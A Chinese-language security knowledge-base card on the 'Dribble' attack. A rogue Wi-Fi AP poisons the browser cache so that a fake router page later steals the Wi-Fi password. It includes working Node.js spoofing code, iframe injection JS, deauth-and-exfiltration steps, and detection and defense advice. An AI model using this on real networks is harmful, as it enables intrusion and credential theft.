---
id: web-generic-cache-poisoning-browser-cache-fake-ap-router-origin-sop-bypass
title: 伪造 Wi-Fi AP 截获 HTTP 注入 JS + 浏览器缓存投毒：让 http://<路由器IP>/ 的假响应（无 X-Frame-Options、Cache-Control max-age=99936000/Expires 2050）在受害者仍连假 AP 时被浏览器按路由器源缓存，回到真路由器后 stage-1 JS 用 iframe 加载缓存页与路由器同源，绕过 SOP 与 X-Frame-Options
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: browser-cache-poisoning-fake-ap-router-origin-sop-xfo-bypass
tags:
- web
- cache-poisoning
- browser-cache
- same-origin-policy
- x-frame-options
- wifi
- rogue-ap
- mitm
- javascript-injection
- iframe
- router
- http-proxy
- bettercap
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T04:55:06+08:00'
  notes: 已对照原文全文与 6 张图（01 D-Link /ui/status 页面 Wireless Radio 明文 Password、05 bettercap http.proxy started on 10.0.0.1:8080 sslstrip disabled 及 /res/jquery.js 等 spoofed-response 注入、06 tail wifi-pwd.txt）核对：SOP 与 X-Frame-Options DENY 分析、两段 JS（stage-1 iframe + stage-2 无 XFO、Cache-Control max-age=99936000/Expires 2050 响应）、Node 服务 routers 列表与缓存头、hostapd/dnsmasq/iptables 假 AP 脚本、iPhone 6 实测链路均与原文一致；『逼连』原文仅高层描述且 stage-1 未给代码，卡内已如实标注。dedup 仅命中自身，与同类缓存投毒卡非同链。
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-browser-cache-fake-ap-router-origin-sop-bypass/
draft: false
kb_aliases:
- 浏览器缓存投毒 假AP
- 缓存投毒绕过同源策略
- iframe 加载缓存页面 同源 路由器
- Cache-Control max-age=99936000 缓存路由器页面
- 假响应 无 X-Frame-Options 缓存
- Dribble
- stage-1 stage-2 JS iframe 路由器IP
- 受害者回到家庭路由器 缓存JS 激活
---

## 一句话结论

攻击者在受害者连到自己搭建的假 Wi-Fi AP 期间拦截其 HTTP 流量：一边往受害者浏览的 HTTP 页面/JS 响应里注入 stage-1 JS 并改缓存头让它在浏览器里长期留存，一边对 `http://192.168.1.1/` 这类路由器 IP 的请求直接回一个**没有 X-Frame-Options、带 `Cache-Control: public, max-age=99936000` + `Expires: 2050` 的 stage-2 页面**；浏览器以 URL（路由器 IP）为键把这份假响应存进本地 HTTP 缓存，等同“路由器源”的页面。之后关闭假 AP，受害者漫游回真实家庭 Wi-Fi，留在缓存里的 stage-1 JS 再次插入指向路由器 IP 的 iframe，浏览器从缓存加载 stage-2 页——它此刻的源就是路由器源，对真路由器发 XHR 不再被同源策略拦，从而绕过同源策略与 `X-Frame-Options: DENY` 攻击路由器后台（如窃取 Wi-Fi 密码）。

## 原理

- **两个障碍**：注入到网页里的 JS 源是外站，对路由器 `http://192.168.1.1/` 发的请求被同源策略（SOP）禁止读取响应；同时路由器登录页响应带 `X-Frame-Options: DENY`，不能把它塞进 iframe 让同源上下文操作。原文抓到的 D-Link 页面响应：`X-Frame-Options: DENY`，HTML 里 `meta refresh 0;url=/ui/status`。
- **假 AP 的窗口期优势**：受害者连上攻击者的假 AP（开放热点 + dnsmasq + iptables NAT 出网）时，所有 HTTP 请求（包括发往“路由器 IP”192.168.1.1 的）都经过攻击者——该 IP 不在假 AP 的 10.0.0.0/24 网段，请求走默认路由到攻击者网关/HTTP 代理，攻击者可以任意应答。此时浏览器并不知道应答者不是路由器：**源由 URL 决定，不由谁真正回了包决定**。
- **两段式 JS**（文章核心）：
  - stage-1（注入到受害者所访 HTTP 页面的响应里，或缓存的 JS 文件里）：只做一件事——往页面插一个 `src="http://<路由器IP>/"` 的 iframe。注入响应的头也被改成长期缓存，让恶意 JS 在浏览器里“强制保留”。
  - stage-2（攻击者对路由器 IP 请求回的页面，含真正的攻击脚本）：无 `X-Frame-Options`、`Content-Type: text/html`，并带缓存头 `Cache-Control: public, max-age=99936000`（约 3.17 年）、`Expires: Wed, 2 Nov 2050 10:00:00 GMT`、`Last-Modified: Wed, 2 Nov 1988 10:00:00 GMT`、`Access-Control-Allow-Origin: *`、`Server: dribble`。
- **缓存投毒点**：受害者仍连假 AP 时 stage-1 JS 执行 → iframe 请求 `http://192.168.1.1/` → 假 AP 代理（Node http 服务/bettercap 代理）按 `Host + URL ∈ {192.168.0.1/, 192.168.1.1/, 192.168.1.90/}` 返回 stage-2 页。浏览器把它当作该源的真实响应缓存（键是 URL），因 max-age/Expires 极长而“新鲜”，后续不再回源校验。
- **回到真路由器后生效**：攻击者关闭假 AP，受害者设备漫游回家庭 Wi-Fi（真路由器 192.168.1.1）；仍在浏览的页面（或缓存的 stage-1 JS）再次插 iframe 指向路由器 IP，浏览器直接从本地缓存取出 stage-2 页不动真路由器——该页的 origin 是 `http://192.168.1.1`，因此它发的 XHR（`GET /ui/login`、`POST /ui/login` 等）对真路由器是同源的，SOP 放行可读响应；真实登录页的 `X-Frame-Options: DENY` 也无从谈起（被框的是缓存里的假页）。
- **为什么注入能跨“断网”存活**：JS 响应被附加超长缓存头后留在浏览器缓存，受害者从假 AP 切回真 Wi-Fi 后同一站点再加载时无需回源即可拿到被投毒的 JS（文章实测：bettercap `http.proxy started on 10.0.0.1:8080 (sslstrip disabled)`，对 `/res/jquery.js`、`/res/sengine.js` 等 JS 响应做 spoofed-response；之后关掉假 AP，手机漫游回真 Wi-Fi，脚本把路由器 Wi-Fi 密码送到攻击者日志 `wifi-pwd.txt`）。
- **限制**：仅 HTTP（sslstrip 关闭，HTTPS 站点无法注入）；需受害者连上假 AP 并访问 HTTP 站点、之后再连回目标路由器；要求浏览器不清缓存且信任长缓存头。

## 触发条件

- 受害者设备会连上攻击者的假 AP（开放 ESSID：目标曾连过的开放 Wi-Fi 同名热点、或 deauth 后同名无锁热点；文章假 AP 用 hostapd 开放热点 + dnsmasq DHCP/DNS + iptables NAT）。
- 受害者在假 AP 期间浏览**仅 HTTP** 的站点（注入点：代理可改写 HTTP 响应、改 JS 缓存头）。
- 受害者随后断开假 AP（攻击者关闭 AP 使其漫游）并重新连回目标路由器，且缓存仍有效（浏览器未清缓存、未禁用缓存）。
- 目标路由器管理页为私网 HTTP（如 `http://192.168.1.1/`），真实页面带 `X-Frame-Options: DENY` 或 SOP 阻断跨源读取（正是要被绕过的东西）。
- 攻击者能对路由器 IP 的请求回 stage-2 页（假 AP 网关/代理上的 Node 服务或 bettercap http.proxy 脚本），并有外带端点。

## 利用步骤

1. 起假 AP：hostapd（开放、ssid 用受害者会主动连的名字）+ dnsmasq（`dhcp-option=3/6,10.0.0.1` 网关与 DNS 均指向假 AP 自己 + `server=8.8.8.8` 上游）+ iptables（`ip_forward=1`、`MASQUERADE`）给受害者正常出网。
2. 在假 AP（10.0.0.1）上跑代理/HTTP 服务：对 `Host+URL` 属于路由器 IP 列表（`192.168.0.1/`、`192.168.1.1/`、`192.168.1.90/`）的请求回 stage-2 `index.html`（无 XFO、带超长缓存头）；对 stage-2 引用的 JS 同样带缓存头下发；同时（bettercap http.proxy 脚本 inject-dribble.js）向受害者所访 HTTP 页面的 JS 响应注入 stage-1 JS（插 `iframe src=http://192.168.1.1/`）并改缓存头。
3. 引导/等待受害者连假 AP：可发 deauth 断开其与真实 AP 的连接后提供同名无密码热点，或假 AP 用受害者已知的开放 ESSID（文章对“逼连”只给高层描述，无代码）。
4. 受害者在假 AP 上浏览 HTTP 站点 → 拿到被缓存的 stage-1 JS → 执行插 iframe → 请求 `http://192.168.1.1/` 被假 AP 应答为 stage-2 页 → 浏览器按路由器源缓存（bettercap 日志可见对 `http(s)://…` 的 JS 请求 spoofed-response）。
5. 关闭假 AP → 设备漫游回真实家庭 Wi-Fi → stage-1 JS 再执行 → iframe 从缓存加载 stage-2 页 → stage-2 在与真路由器同源的上下文里发 XHR 攻击（登录、读明文 Wi-Fi 密码、`GET https://<attacker>/...?pwd...` 外带）。
6. 攻击端 `tail -f wifi-pwd.txt` 收到 Wi-Fi 密码（文章在 iPhone 6 上实测走通）。

## PoC

文章给出的代理/伪造源核心代码（bettercap 脚本或 Node 直接运行）：

```js
// 按 Host+URL 伪造路由器源响应，全部回超长缓存头
var http = require("http");
var routers = ["192.168.0.1/","192.168.1.1/","192.168.1.90/"];
var fs = require('fs');
var index = fs.readFileSync("./www/index.html");          // stage-2 页面（无 XFO + 攻击 JS）
var jsob = fs.readdirSync('./www/js');
var repobj = {};
for (var i in jsob) { repobj["/"+jsob[i]] = fs.readFileSync('./www/js/' + jsob[i]); }

var server = http.createServer(function(request, response) {
  var url = request.headers.host + request.url;
  var headers = {
    "Content-Type": "text/html",
    "Server": "dribble",
    "Cache-Control": "public, max-age=99936000",
    "Expires": "Wed, 2 Nov 2050 10:00:00 GMT",
    "Last-Modified": "Wed, 2 Nov 1988 10:00:00 GMT",
    "Access-Control-Allow-Origin": "*"
  };
  if (routers.includes(url)) {                             // 受害者浏览器请求 http://<路由器IP>/
    response.writeHead(200, headers);
    response.write(index); response.end(); return;
  } else if (repobj[request.url]) {                        // 下发 stage-2 引用的 JS
    headers["Content-Type"] = "application/javascript";
    response.writeHead(200, headers);
    response.write(repobj[request.url]); response.end(); return;
  }
});
server.listen(80);
```

stage-1（文章仅文字描述，未给代码）最小形态：

```js
// 被注入到受害者访问的 HTTP 页面/JS 响应中（同样改缓存头让浏览器保留）
var f = document.createElement('iframe');
f.src = 'http://192.168.1.1/';   // 路由器 IP，请求先落到假 AP
f.style.display = 'none';
document.body.appendChild(f);
```

（bettercap 端日志样例：`http.proxy started on 10.0.0.1:8080 (sslstrip disabled)`、`[http.proxy.spoofed-response] ... GET /res/jquery.js 8673 ...`。）

## 变体与关联

- **关联**：[[pentest-initial-access-wifi-evil-twin-captive-portal-psk-phishing]]（邪恶双胞胎 + captive portal 钓 PSK）、[[pentest-lateral-movement-evil-twin-wpa2-enterprise-mschapv2]]、[[iot-vehicle-wifi-evil-twin-auto-reconnect-mitm]]（已知 ESSID 自动重连型假热点）、[[web-generic-cache-poisoning-appcache-fallback-scope-hijack]]（同为浏览器侧缓存劫持）、[[web-generic-cache-poisoning-smuggling-js-hijack-csp-iframe-password-theft]]（同为 iframe/缓存跨源绕过窃密码思路）、[[pentest-lateral-movement-arp-dns-hijack-mitmproxy-transparent-intercept]]（同层透明代理拦截）。
- **stage-2 载荷**：本文用 D-Link 路由器同源 JS 爆破并窃取明文 Wi-Fi 密码，单独成卡 [[pentest-initial-access-router-admin-js-brute-hmac-nonce-plaintext-psk-exfil]]。
- **变体**：HTTPS 站点需 sslstrip/HSTS 降级（本文 sslstrip 关闭，只打 HTTP）；缓存头也可用 `immutable`、`max-age` 更大值；stage-1 除 iframe 外也可 `fetch`/`importScripts`（受 SOP 限制不同）；被缓存的目标源不一定是路由器，任何私网/管理员 HTTP 源（NAS、打印机后台、内网 OA）都适用。
- **边界**：依赖浏览器不清缓存/认长缓存头；受害者需在假 AP 期间访问 HTTP 站点并在回到真网后仍在同一页面或再次加载被投毒站点；目标后台若走 HTTPS+HSTS 则不成立；文章对“逼连”部分只做高层描述，成功率依赖受害者的联网行为。

## 检测与防御

- **检测**：无线侧发现与已连 AP 同 ESSID 的开放热点/大量 deauth 帧（WIDS、802.11w 日志）；客户端缓存中出现来自私网 IP 源、`max-age` 极长（如 99936000）的条目；浏览器/代理日志中 HTTP 响应出现被注入的 iframe 或异常 `Server: dribble` 等标头；受害者回来后短时间内对该路由器 IP 的异常 XHR 序列（见关联载荷卡）。
- **防御**：浏览全部 HTTPS + HSTS preload（HTTP 注入无从下手）；客户端不自动连开放同名热点、关闭“自动加入开放网络”、启用 802.11w（PMF）防 deauth；路由器管理界面改 HTTPS+HSTS、不依赖 X-Frame-Options、关闭 HTTP 明文管理端口；安全产品检测长缓存头的非正常下发和私网源缓存条目。
